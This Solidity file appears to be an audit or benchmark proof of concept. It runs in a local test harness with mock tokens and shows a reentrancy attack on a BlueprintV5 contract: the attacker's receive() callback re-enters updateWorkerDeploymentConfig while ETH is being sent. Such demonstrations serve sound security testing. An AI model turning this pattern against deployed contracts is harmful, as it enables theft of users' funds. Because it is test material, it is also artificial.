// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Attacker_9114_L09_r1 {
    BlueprintV5 public bp;
    MockERC20 public token;
    bytes32 public projectId;
    bytes32 public requestID;
    bool public reentered;
    bool public attackSucceeded;

    constructor(BlueprintV5 _bp, MockERC20 _token) {
        bp = _bp;
        token = _token;
    }

    function setup(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        token.approve(address(bp), type(uint256).max);
    }

    function createAgent() external {
        bp.createAgentWithToken(projectId, "proposal", address(0), "url", address(token));
    }

    function attack() external payable {
        bp.userTopUp(address(token), 100e18);
        (bool ok,) = address(bp).call{value: msg.value}(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(token), projectId, requestID, "config"
            )
        );
        attackSucceeded = ok;
    }

    receive() external payable {
        bp.updateWorkerDeploymentConfig(address(token), projectId, requestID, "reentrant");
        reentered = true;
    }
}

contract Exploit_9114_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        Attacker_9114_L09_r1 attacker = new Attacker_9114_L09_r1(blueprint, mockToken);
        _attacker(address(attacker));

        mockToken.mint(address(attacker), 1000e18);

        bytes32 pid = bytes32(uint256(0x1234));
        attacker.setup(pid, bytes32(0));
        attacker.createAgent();

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(address(attacker));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        vm.deal(address(attacker), 2 ether);
        attacker.attack{value: 2 ether}();

        assertTrue(attacker.reentered(), "reentrancy did not occur");
    }
}
